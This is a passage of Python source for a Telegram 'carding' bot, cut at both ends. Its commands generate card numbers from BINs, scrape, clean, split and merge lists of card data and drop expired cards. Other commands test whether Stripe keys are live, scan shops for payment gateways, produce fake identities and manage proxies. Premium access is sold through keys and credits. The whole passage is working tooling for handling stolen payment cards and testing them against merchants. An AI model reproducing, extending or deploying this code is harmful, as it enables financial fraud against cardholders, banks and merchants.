    except Exception:
        await status_msg.edit(premium_emoji("❌ Test Failed! Not Added."), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/rmsites?\s+(.+)"))
async def remove_shopify_site(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    m = event.pattern_match
    if not m:
        return
    user_id = event.sender_id
    site_to_remove = m.group(1).strip()
    if not site_to_remove.startswith("http"):
        site_to_remove = f"https://{site_to_remove}"
    if await remove_user_site(user_id, site_to_remove):
        await event.reply(premium_emoji("✅ Site removed!"), parse_mode="html")
    else:
        await event.reply(premium_emoji("❌ Site not found in your list!"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/rmglobal\s+(.+)"))
async def remove_global_site_command(event):
    if not is_admin(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>\n\nOnly admins can use this command."), parse_mode="html")
        return
    m = event.pattern_match
    if not m:
        return
    url_to_remove = m.group(1).strip()
    current_sites = load_sites()
    if url_to_remove not in current_sites:
        await event.reply(premium_emoji(f"❌ Site not found in global list: <code>{url_to_remove}</code>"), parse_mode="html")
        return
    new_sites = [site for site in current_sites if site != url_to_remove]
    async with aiofiles.open(SITES_FILE, "w", encoding="utf-8") as f:
        for site in new_sites:
            await f.write(f"{site}\n")
    await event.reply(premium_emoji(f"✅ <b>Global Site Removed!</b>\n\n<code>{url_to_remove}</code> deleted from <code>sites.txt</code>."), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/mysites$"))
async def view_user_sites(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    user_sites = get_user_sites_sync(event.sender_id)
    if not user_sites:
        await event.reply(premium_emoji("📋 Your Sites: <code>0</code>\nUse <code>/addsites url</code>"), parse_mode="html")
        return
    txt = "\n".join(f"{i+1}. <code>{s[:60]}</code>" for i, s in enumerate(user_sites[:30]))
    await event.reply(premium_emoji(f"📋 <b>Your Sites ({len(user_sites)}):</b>\n\n{txt}"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/clearsites$"))
async def clear_user_sites_cmd(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    await clear_user_sites(event.sender_id)
    await event.reply(premium_emoji("✅ Cleared your personal sites!"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/sites?(?:@\w+)?$"))
async def site_check_command(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    sites = load_sites() if is_admin(event.sender_id) else get_user_sites_sync(event.sender_id)
    if not sites:
        await event.reply(premium_emoji("❌ No sites available."), parse_mode="html")
        return
    msg = await event.reply(premium_emoji(f"⚡ Checking <code>{len(sites)}</code> site(s)..."), parse_mode="html")
    alive, dead = await fast_site_check(sites, proxies=load_proxies())
    await msg.edit(premium_emoji(f"✅ <b>Site Check Complete</b>\nAlive: <code>{len(alive)}</code> | Dead: <code>{dead}</code>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/addproxy(?:@\w+)?(?:\s|$)"))
async def addproxy_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    PENDING_PROXY_FILE_USERS[event.sender_id] = time.monotonic()
    await event.reply(premium_emoji("📥 <b>Proxy file (.txt/.csv/.json) bhejo!</b>"), parse_mode="html")


@bot.on(events.NewMessage(func=lambda e: bool(getattr(e, "file", None)) and not (e.message.text or "").startswith("/")))
async def proxy_file_listener(event):
    uid = event.sender_id
    req_t = PENDING_PROXY_FILE_USERS.get(uid)
    if req_t is None or (time.monotonic() - req_t) > _PENDING_PROXY_PROMPT_TTL_SEC:
        PENDING_PROXY_FILE_USERS.pop(uid, None)
        return
    PENDING_PROXY_FILE_USERS.pop(uid, None)
    fpath = await event.download_media()
    try:
        async with aiofiles.open(fpath, "r", encoding="utf-8", errors="ignore") as f:
            content = await f.read()
    finally:
        try:
            os.remove(fpath)
        except Exception:
            pass
    extracted = extract_proxies_from_text(content)
    if not extracted:
        await event.reply(premium_emoji("❌ Koi valid proxy nahi mili."), parse_mode="html")
        return
    existing = set(load_proxies())
    new_px = [p for p in extracted if p not in existing]
    if new_px:
        async with aiofiles.open(PROXY_FILE, "a", encoding="utf-8") as f:
            for p in new_px:
                await f.write(f"{p}\n")
    await event.reply(premium_emoji(f"✅ Added <code>{len(new_px)}</code> new proxy(s). Total: <code>{len(load_proxies())}</code>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/(?:proxy|proxycount|proxies)(?:@\w+)?$"))
async def proxy_count_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    await event.reply(premium_emoji(f"🔌 <b>Total Proxies:</b> <code>{len(load_proxies())}</code>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/(?:fetchproxy|syncproxy)(?:@\w+)?$"))
async def fetch_proxy_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    ok, cnt, info = await fetch_and_save_proxyscrape_proxies()
    await event.reply(premium_emoji(f"{'✅' if ok else '❌'} <code>{info}</code> (Total: <code>{cnt}</code>)"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/gen\s+(.+)"))
async def gen_cc_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    m = event.pattern_match
    if not m:
        return
    uid = event.sender_id
    if not (is_premium(uid) or is_admin(uid)):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return
    args = m.group(1).strip().split()
    bins = [a for a in args if a.isdigit() and len(a) <= 6]
    cnt = min(max(int(next((a for a in args if a.isdigit() and len(a) > 6), 1000)), 1), 100000)
    if not bins:
        await event.reply(premium_emoji("❌ Usage: <code>/gen 453201 1000</code>"), parse_mode="html")
        return
    cards = []
    for b in bins:
        cards.extend(generate_cc(b, max(1, cnt // len(bins))))
    cards = cards[:cnt]
    fn = f"gen_{uid}_{int(time.time())}.txt"
    async with aiofiles.open(fn, "w", encoding="utf-8") as f:
        await f.write("\n".join(cards) + "\n")
    await event.reply(premium_emoji(f"✅ Generated <code>{len(cards)}</code> cards."), file=fn, parse_mode="html")
    try:
        os.remove(fn)
    except Exception:
        pass


@bot.on(events.NewMessage(pattern=r"^/scrape(?:@\w+)?(?:\s|$)"))
async def pure_scrape_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("📄 Reply to CC .txt file with /scrape"), parse_mode="html")
        return
    reply_msg = await event.get_reply_message()
    if not reply_msg or not reply_msg.file or not str(reply_msg.file.name).endswith(".txt"):
        await event.reply(premium_emoji("❌ Sirf .txt file reply kar."), parse_mode="html")
        return
    status = await event.reply(premium_emoji("<b>⚡ Pure CC Scraper Running...</b>"), parse_mode="html")
    file_path = None
    try:
        file_path = await reply_msg.download_media()
        async with aiofiles.open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            content = await f.read()
        raw_cards = extract_cc(content)
        total_found = len(raw_cards)
        unique_cards = list(dict.fromkeys(raw_cards))
        duplicates_removed = total_found - len(unique_cards)
        now = datetime.now()
        valid_cards = []
        expired = 0
        for card in unique_cards:
            try:
                _, month, year, _ = card.split("|")
                y = int(year) if len(year) == 4 else 2000 + int(year)
                m = int(month)
                if y < now.year or (y == now.year and m < now.month):
                    expired += 1
                else:
                    valid_cards.append(card)
            except Exception:
                valid_cards.append(card)
        summary = (
            f"<b>✅ 𝗦𝗖𝗥𝗔𝗣𝗘 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"📊 𝗧𝗼𝘁𝗮𝗹 𝗙𝗼𝘂𝗻𝗱 : <code>{total_found}</code>\n"
            f"🗑 𝗗𝘂𝗽𝗹𝗶𝗰𝗮𝘁𝗲𝘀 : <code>{duplicates_removed}</code>\n"
            f"⏰ 𝗘𝘅𝗽𝗶𝗿𝗲𝗱 : <code>{expired}</code>\n"
            f"✅ 𝗩𝗮𝗹𝗶𝗱 𝗖𝗖 : <code>{len(valid_cards)}</code>"
        )
        await status.edit(premium_emoji(summary), parse_mode="html")
        if valid_cards:
            clean_file = f"Cleaned_CC_{user_id}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            async with aiofiles.open(clean_file, "w", encoding="utf-8") as f:
                for c in valid_cards:
                    await f.write(f"{c}\n")
            await bot.send_message(user_id, premium_emoji(f"📄 <b>Valid CC:</b> <code>{len(valid_cards)}</code>"), file=clean_file, parse_mode="html")
            try:
                os.remove(clean_file)
            except Exception:
                pass
    finally:
        if file_path and os.path.exists(file_path):
            try:
                os.remove(file_path)
            except Exception:
                pass


@bot.on(events.NewMessage(pattern=r"^/split(?:\s+(\d+))?$"))
async def split_file_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    m = event.pattern_match
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("❌ Reply to a <code>.txt</code> file with <code>/split 500</code>"), parse_mode="html")
        return
    reply_msg = await event.get_reply_message()
    if not reply_msg or not reply_msg.file or not str(reply_msg.file.name).endswith(".txt"):
        await event.reply(premium_emoji("❌ Sirf <code>.txt</code> file reply karo."), parse_mode="html")
        return
    chunk_size = int((m.group(1) if m and m.group(1) else "500"))
    if chunk_size < 10 or chunk_size > 25000:
        await event.reply(premium_emoji("❌ Chunk size 10 se 25,000 ke beech rakho."), parse_mode="html")
        return
    status = await event.reply(premium_emoji("🔄 Splitting file..."), parse_mode="html")
    file_path = await reply_msg.download_media()
    try:
        async with aiofiles.open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            content = await f.read()
    finally:
        try:
            os.remove(file_path)
        except Exception:
            pass
    cards = extract_cc(content)
    if not cards:
        await status.edit(premium_emoji("❌ File mein koi valid cards nahi mile."), parse_mode="html")
        return
    chunks = [cards[i:i + chunk_size] for i in range(0, len(cards), chunk_size)]
    for idx, chunk in enumerate(chunks, 1):
        part_file = f"split_{user_id}_part{idx}_of_{len(chunks)}.txt"
        async with aiofiles.open(part_file, "w", encoding="utf-8") as f:
            await f.write("\n".join(chunk) + "\n")
        await bot.send_message(event.chat_id, premium_emoji(f"📄 <b>Part {idx}/{len(chunks)}</b> — <code>{len(chunk)}</code> cards"), file=part_file, parse_mode="html")
        try:
            os.remove(part_file)
        except Exception:
            pass
        await asyncio.sleep(0.3)
    await status.edit(premium_emoji(f"✅ <b>Split Complete!</b> Total: <code>{len(cards)}</code> | Files: <code>{len(chunks)}</code>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/merge(?:\s+(done|cancel))?$"))
async def merge_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    m = event.pattern_match
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return
    arg = (m.group(1) if m and m.group(1) else "").lower()
    if arg == "cancel":
        MERGE_SESSIONS.pop(user_id, None)
        await event.reply(premium_emoji("❌ Merge session cancelled."), parse_mode="html")
        return
    if arg == "done":
        sess = MERGE_SESSIONS.pop(user_id, None)
        if not sess or not sess["cards"]:
            await event.reply(premium_emoji("❌ Koi cards merge ke liye collect nahi hue."), parse_mode="html")
            return
        unique_cards = list(dict.fromkeys(sess["cards"]))
        out_file = f"merged_{user_id}_{int(time.time())}.txt"
        async with aiofiles.open(out_file, "w", encoding="utf-8") as f:
            await f.write("\n".join(unique_cards) + "\n")
        await event.reply(premium_emoji(f"✅ <b>Merge Complete!</b> Unique Cards: <code>{len(unique_cards)}</code>"), file=out_file, parse_mode="html")
        try:
            os.remove(out_file)
        except Exception:
            pass
        return
    MERGE_SESSIONS[user_id] = {"cards": [], "files": 0}
    await event.reply(premium_emoji("📂 <b>Merge Mode Active!</b> Apne <code>.txt</code> files bhejo, phir <code>/merge done</code> bhejo."), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/sk\s+(\S+)"))
async def stripe_key_check_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    m = event.pattern_match
    if not m:
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return
    key = m.group(1).strip()
    if not key.startswith(("pk_live_", "pk_test_", "sk_live_", "sk_test_")):
        await event.reply(premium_emoji("❌ Invalid Stripe Key!"), parse_mode="html")
        return
    status_msg = await event.reply(premium_emoji("🔄 Checking Stripe Key..."), parse_mode="html")
    t0 = time.monotonic()
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=15)) as session:
            async with session.post("https://api.stripe.com/v1/payment_methods", data={"key": key}) as resp:
                ms = int((time.monotonic() - t0) * 1000)
                body = await resp.json(content_type=None)
                err_msg = body.get("error", {}).get("message", "") if isinstance(body, dict) else ""
                st_label = "✅ VALID" if resp.status == 200 else ("⚠️ VALID" if resp.status == 401 else "❌ INVALID")
        await status_msg.edit(premium_emoji(f"🔑 <b>STRIPE KEY CHECK</b>\nStatus: {st_label} | <code>{ms}ms</code>\nInfo: <code>{err_msg[:90] or 'OK'}</code>"), parse_mode="html")
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Error: {str(e)[:80]}"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/scg\s+(\S+)"))
async def site_gateway_scanner_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    m = event.pattern_match
    if not m:
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return
    url = m.group(1).strip()
    if not url.startswith("http"):
        url = f"https://{url}"
    status_msg = await event.reply(premium_emoji(f"🔍 Scanning <code>{url}</code>..."), parse_mode="html")
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=25), headers={"User-Agent": "Mozilla/5.0"}) as session:
            async with session.get(url, ssl=False, allow_redirects=True) as resp:
                html = await resp.text(errors="ignore")
                status_code = resp.status
        h = html.lower()
        gateways = [n for n, needles in [("Shopify", ("myshopify.com", "cdn.shopify.com")), ("Stripe", ("js.stripe.com", "pk_live_")), ("PayPal", ("paypal.com/sdk", "paypalobjects.com")), ("Braintree", ("braintreegateway.com",))] if any(k in h for k in needles)]
        await status_msg.edit(premium_emoji(f"🔍 <b>SITE SCAN</b>\nURL: <code>{url}</code> | HTTP: <code>{status_code}</code>\nGateways: <code>{', '.join(gateways) or 'None'}</code>"), parse_mode="html")
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Scan Error: {str(e)[:80]}"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/ip\s+(\S+)"))
async def ip_lookup_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    m = event.pattern_match
    if not m:
        return
    ip_address = m.group(1).strip()
    if not re.match(r"^(\d{1,3}\.){3}\d{1,3}$", ip_address):
        await event.reply(premium_emoji("❌ Invalid IPv4 address!"), parse_mode="html")
        return
    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=12)) as session:
        async with session.get(f"https://ipinfo.io/{ip_address}/json") as resp:
            data = await resp.json(content_type=None)
    await event.reply(premium_emoji(f"🌐 <b>IP:</b> <code>{data.get('ip', '-')}</code>\n🏢 <b>Org:</b> <code>{data.get('org', '-')}</code>\n📍 <b>Loc:</b> <code>{data.get('city', '-')}, {data.get('country', '-')}</code>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/iban\s+([A-Za-z0-9\s]+)"))
async def iban_lookup_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    m = event.pattern_match
    if not m:
        return
    iban = re.sub(r"\s+", "", m.group(1)).upper()
    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=12)) as session:
        async with session.get(f"https://openiban.com/validate/{iban}?getBIC=true&validateBankCode=true") as resp:
            data = await resp.json(content_type=None)
    await event.reply(premium_emoji(f"🏦 <b>IBAN:</b> <code>{iban}</code>\n✅ <b>Valid:</b> <code>{bool(data.get('valid'))}</code>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/fake(?:\s+([a-zA-Z]{2}))?$"))
async def fake_identity_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    m = event.pattern_match
    cc_code = (m.group(1) if m and m.group(1) else "us").lower()
    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=15), headers={"Accept": "application/json"}) as session:
        async with session.get("https://api.namefake.com/english-united-states/" if cc_code == "us" else "https://api.namefake.com/") as resp:
            data = await resp.json(content_type=None)
    await event.reply(premium_emoji(f"👤 <b>Name:</b> <code>{data.get('name', 'N/A')}</code>\n📧 <b>Email:</b> <code>{data.get('email_u', 'user')}@{data.get('email_d', 'example.com')}</code>\n📞 <b>Phone:</b> <code>{data.get('phone_h', 'N/A')}</code>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/bin\s+(\d{6,16})"))
async def bin_lookup_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    m = event.pattern_match
    if not m:
        return
    bin_num = m.group(1).strip()[:6]
    brand, btype, level, bank, country, flag = await get_bin_info(bin_num)
    await event.reply(premium_emoji(f"🔍 <b>BIN:</b> <code>{bin_num}</code>\n🏷️ <code>{brand}</code> - <code>{btype}</code> - <code>{level}</code>\n🏦 <code>{bank}</code>\n🌍 <code>{country}</code> {flag}"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/clean(?:@\w+)?$"))
async def clean_cards_file_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("📄 Reply to a <code>.txt</code> file with <code>/clean</code>"), parse_mode="html")
        return
    rep = await event.get_reply_message()
    if not rep or not rep.file or not str(rep.file.name).endswith(".txt"):
        await event.reply(premium_emoji("❌ Sirf .txt file reply karo."), parse_mode="html")
        return
    fpath = await rep.download_media()
    try:
        async with aiofiles.open(fpath, "r", encoding="utf-8", errors="ignore") as f:
            content = await f.read()
    finally:
        try:
            os.remove(fpath)
        except Exception:
            pass
    cards = list(dict.fromkeys(extract_cc(content)))
    out_fn = f"clean_{event.sender_id}_{int(time.time())}.txt"
    async with aiofiles.open(out_fn, "w", encoding="utf-8") as f:
        await f.write("\n".join(cards) + "\n")
    await event.reply(premium_emoji(f"✅ Cleaned <code>{len(cards)}</code> unique cards."), file=out_fn, parse_mode="html")
    try:
        os.remove(out_fn)
    except Exception:
        pass


@bot.on(events.NewMessage(pattern=r"^/collect(?:@\w+)?$"))
async def start_collect_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    uid = event.sender_id
    COLLECT_DATA[uid] = {"cards": [], "expire": datetime.now() + timedelta(minutes=10)}
    await event.reply(premium_emoji("📥 <b>Collect Mode ON!</b> Send CC messages now."), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/key\s+(\d+)\s+(\d+)$"))
async def gen_key_cmd(event):
    if event.sender_id not in KEY_ADMINS:
        return
    m = event.pattern_match
    if not m:
        return
    count = min(max(int(m.group(1)), 1), 200)
    days = min(max(int(m.group(2)), 1), 3650)
    keys = [generate_key(days) for _ in range(count)]
    async with aiofiles.open(KEYS_FILE, "a", encoding="utf-8") as f:
        for k in keys:
            await f.write(f"{k}\n")
    await event.reply(premium_emoji(f"✅ Generated <code>{count}</code> keys ({days}D):\n" + "\n".join(f"<code>{k}</code>" for k in keys[:25])), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/redeem\s+(.+)"))
async def redeem_key_cmd(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    m = event.pattern_match
    if not m:
        return
    uid = event.sender_id
    res = redeem_key(m.group(1).strip().upper(), uid)
    if res == "success":
        await event.reply(premium_emoji("🎉 <b>Premium Activated!</b>"), parse_mode="html")
    elif res == "already_premium":
        await event.reply(premium_emoji("⚠️ Premium already active hai!"), parse_mode="html")
    elif res == "used":
        await event.reply(premium_emoji("❌ Key already used hai!"), parse_mode="html")
    else:
        await event.reply(premium_emoji("❌ Invalid key!"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/plan(?:@\w+)?$"))
async def plan_status_cmd(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    uid = event.sender_id
    lim = get_user_tier_limits(uid)
    bal = "∞" if is_admin(uid) else str(get_user_credits(uid))
    msg = (
        f"<b>╭──────────────────────────╮</b>\n"
        f"<b>│     💠 𝙋𝙇𝘼𝙉 & 𝘾𝙍𝙀𝘿𝙄𝙏𝙎 💠     │</b>\n"
        f"<b>╰──────────────────────────╯</b>\n"
        f"<blockquote>\n"
        f"<b>🆔 ID      :</b> <code>{uid}</code>\n"
        f"<b>💠 Tier    :</b> <b>{lim['tier']}</b>\n"
        f"<b>💰 Credits :</b> <code>{bal}</code>\n"
        f"<b>📦 File Cap:</b> <code>{lim['file_cap']} CC</code> | <b>Workers:</b> <code>{lim['workers']}</code>\n"
        f"</blockquote>\n"
        f"<b>🎁 Claim:</b> <code>/claim</code> (<code>+1500</code> every 8h)\n"
        f"<b>🔑 Redeem:</b> <code>/redeem KEY_HERE</code>"
    )
    await event.reply(premium_emoji(msg), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/maintenance(?:\s+(on|off|status))?$", incoming=True))
async def maintenance_toggle_cmd(event):
    if not _is_owner_or_admin(event.sender_id):
        return
    m = event.pattern_match
    arg = (m.group(1) if m and m.group(1) else "status").lower()
    if arg == "on":
        set_maintenance(True)
        await event.reply(premium_emoji("🚧 <b>Maintenance ON</b>"), parse_mode="html")
    elif arg == "off":
        set_maintenance(False)
        await event.reply(premium_emoji("✅ <b>Maintenance OFF</b>"), parse_mode="html")
    else:
        await event.reply(premium_emoji(f"🔧 <b>Maintenance:</b> <code>{'ON' if is_maintenance() else 'OFF'}</code>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/broadcast(?:\s+([\s\S]+))?$"))
async def broadcast_msg_cmd(event):
    if not _is_owner_or_admin(event.sender_id):
        return

    m = event.pattern_match
    caption_text = (m.group(1) if m and m.group(1) else "").strip()
    reply_msg = await event.get_reply_message() if event.is_reply else None

    media = None
    if getattr(event.message, "media", None):
        media = event.message.media
    elif reply_msg and getattr(reply_msg, "media", None):
        media = reply_msg.media

    if not caption_text and reply_msg and (reply_msg.text or reply_msg.message):
        caption_text = (reply_msg.text or reply_msg.message or "").strip()

    if not caption_text and not media:
        await event.reply(
            premium_emoji(
                "❌ <b>Usage:</b>\n"
                "• <code>/broadcast Your message</code>\n"
                "• Kisi <b>file / photo / video</b> ko reply karke <code>/broadcast [optional caption]</code>"
            ),
            parse_mode="html"
        )
        return

    body_html = (
        f"📢 <b>ANNOUNCEMENT</b>\n━━━━━━━━━━━━━━━━━━━━\n{caption_text}"
        if caption_text
        else "📢 <b>ANNOUNCEMENT</b>"
    )

    users = get_all_users()
    chats = _get_all_broadcast_chats()

    status_msg = await event.reply(
        premium_emoji(
            f"📢 <b>Broadcasting...</b>\n"
            f"👥 <b>Users:</b> <code>{len(users)}</code> | 📣 <b>Channels/Groups:</b> <code>{len(chats)}</code>"
        ),
        parse_mode="html"
    )

    u_sent = 0
    u_failed = 0
    for uid in users:
        try:
            if media is not None:
                await bot.send_file(uid, file=media, caption=premium_emoji(body_html), parse_mode="html")
            else:
                await bot.send_message(uid, premium_emoji(body_html), parse_mode="html")
            u_sent += 1
            await asyncio.sleep(0.05)
        except FloodWaitError as e:
            await asyncio.sleep(e.seconds)
            try:
                if media is not None:
                    await bot.send_file(uid, file=media, caption=premium_emoji(body_html), parse_mode="html")
                else:
                    await bot.send_message(uid, premium_emoji(body_html), parse_mode="html")
                u_sent += 1
            except Exception:
                u_failed += 1
        except Exception:
            u_failed += 1

    c_sent = 0
    c_failed = 0
    for chat_target in chats:
        try:
            ent = await _resolve_target_entity(chat_target)
            if media is not None:
                await bot.send_file(ent, file=media, caption=premium_emoji(body_html), parse_mode="html")
            else:
                await bot.send_message(ent, premium_emoji(body_html), parse_mode="html")
            c_sent += 1
            await asyncio.sleep(0.1)
        except FloodWaitError as e:
            await asyncio.sleep(e.seconds)
            try:
                ent = await _resolve_target_entity(chat_target)
                if media is not None:
                    await bot.send_file(ent, file=media, caption=premium_emoji(body_html), parse_mode="html")
                else:
                    await bot.send_message(ent, premium_emoji(body_html), parse_mode="html")
                c_sent += 1
            except Exception:
                c_failed += 1
        except Exception:
            c_failed += 1

    await status_msg.edit(
        premium_emoji(
            f"✅ <b>Broadcast Complete!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"👥 <b>Users Sent:</b> <code>{u_sent}/{len(users)}</code> (Failed: <code>{u_failed}</code>)\n"
            f"📣 <b>Channels/Groups Sent:</b> <code>{c_sent}/{len(chats)}</code> (Failed: <code>{c_failed}</code>)"
        ),
        parse_mode="html"
    )


@bot.on(events.NewMessage(pattern=r"^/fb(?:@\w+)?(?:\s+([\s\S]+))?$"))
async def feedback_submit_cmd(event):
    uid = event.sender_id
    save_user(uid)
    if not await gate_user_access(event, require_full_check=True):
        return
    m = event.pattern_match
    txt = (m.group(1) if m and m.group(1) else "").strip()
    media = event.message.media if getattr(event, "media", None) else None
    if not txt and not media:
        await event.reply(premium_emoji("❌ Feedback message ya screenshot bhejo: <code>/fb Hit laga!</code>"), parse_mode="html")
        return
    fb_id = secrets.token_hex(6).upper()
    _PENDING_FEEDBACKS[fb_id] = {"user_id": uid, "text": txt or "Hit Screenshot", "media": media, "approved": False}
    btn = [[Button.inline("✅ Approved", f"fb_approve:{fb_id}".encode())]]
    await bot.send_message(int(OWNER_ID), premium_emoji(f"📥 <b>Feedback from <code>{uid}</code>:</b>\n{txt}"), file=media, buttons=btn, parse_mode="html")
    try:
        fb_ent = await _resolve_target_entity(-1005903290297)
        await bot.send_message(fb_ent, premium_emoji(f"📥 <b>Feedback from <code>{uid}</code>:</b>\n{txt}"), file=media, parse_mode="html")
    except Exception:
        pass
    await event.reply(premium_emoji("✅ Feedback owner approval ke liye bhej diya gaya hai!"), parse_mode="html")


@bot.on(events.CallbackQuery(pattern=rb"fb_approve:([A-Fa-f0-9]+)"))
async def fb_approve_cb(event):
    if not _is_strict_owner(event.sender_id):
        await event.answer("❌ Owner only!", alert=True)
        return
    m = event.pattern_match
    if not m:
        return
    fb_id = m.group(1).decode("utf-8").upper()
    fb = _PENDING_FEEDBACKS.get(fb_id)
    if not fb or fb.get("approved"):
        await event.answer("⚠️ Already processed or expired!", alert=True)
        return
    fb["approved"] = True
    await event.answer("✅ Approved!", alert=False)
    try:
        await event.edit(buttons=None)
    except Exception:
        pass


@bot.on(events.NewMessage(pattern=r"^/addadmin(?:\s+(\d+))?$"))
async def add_admin_handler(event):
    if not _is_strict_owner(event.sender_id):
        return
    m = event.pattern_match
    raw_id = m.group(1) if m else None
    if not raw_id or not raw_id.isdigit():
        await event.reply(premium_emoji("❌ Usage: <code>/addadmin USER_ID</code>"), parse_mode="html")
        return
    admins = add_bot_admin(int(raw_id))
    await event.reply(premium_emoji(f"✅ Added admin <code>{raw_id}</code> (Total: <code>{len(admins)}</code>)"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/rmadmin(?:\s+(\d+))?$"))
async def rm_admin_handler(event):
    if not _is_strict_owner(event.sender_id):
        return
    m = event.pattern_match
    raw_id = m.group(1) if m else None
    if not raw_id or not raw_id.isdigit():
        await event.reply(premium_emoji("❌ Usage: <code>/rmadmin USER_ID</code>"), parse_mode="html")
        return
    ok, admins = remove_bot_admin(int(raw_id))
    await event.reply(premium_emoji(f"{'🗑 Removed' if ok else '⚠️ Failed'} admin <code>{raw_id}</code>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/admins(?:@\w+)?$"))
async def list_admins_handler(event):
    if not _is_strict_owner(event.sender_id):
        return
    dyn = load_dynamic_admins()
    await event.reply(premium_emoji(f"👑 <b>Owner:</b> <code>{OWNER_ID}</code>\n🛡️ <b>Extra Admins:</b> <code>{dyn}</code>"), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/owner(?:@\w+)?$"))
async def owner_panel_handler(event):
    if not _is_strict_owner(event.sender_id):
        return
    msg = (
        f"👑 <b>OWNER PANEL</b>\n"
        f"• <code>/addadmin ID</code> · <code>/rmadmin ID</code> · <code>/admins</code>\n"
        f"• <code>/pauseall</code> · <code>/resumeall</code> · <code>/stopall</code>\n"
        f"• <code>/broadcast MSG</code> · <code>/maintenance on|off</code>"
    )
    await event.reply(premium_emoji(msg), parse_mode="html")


@bot.on(events.NewMessage(pattern=r"^/admin(?:@\w+)?$"))
async def admin_panel_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    await event.reply(
        premium_emoji(
            "🛡️ <b>ADMIN PANEL</b>\n"
            "• <code>/addchannel ID [URL] [Label]</code> · <code>/rmchannel ID</code> · <code>/channels</code>\n"
            "• <code>/api</code> · <code>/addapi URL</code> · <code>/rmapi NUM_or_URL</code>\n"
            "• <code>/stats</code> · <code>/broadcast MSG</code> · <code>/maintenance on|off</code> · <code>/Notice MSG</code>\n"
            "• <code>/gates</code> · <code>/setgate GATE active|disabled|upcoming</code>"
        ),
        parse_mode="html",
    )


async def _build_shopify_api_panel():
    _sync_api_metrics()
    lines = ["🌐 <b>SHOPIFY API NODES</b>\n━━━━━━━━━━━━━━━━━━━━"]
    buttons = []
    for i, api in enumerate(SHOPIFY_APIS, 1):
        st = _api_metrics.get(api, {})
        disabled = api in _disabled_apis
        healthy = st.get("healthy", False)
        if disabled:
            icon, label = "⛔", "DISABLED"
        elif healthy:
            icon, label = "✅", "ONLINE"
        else:
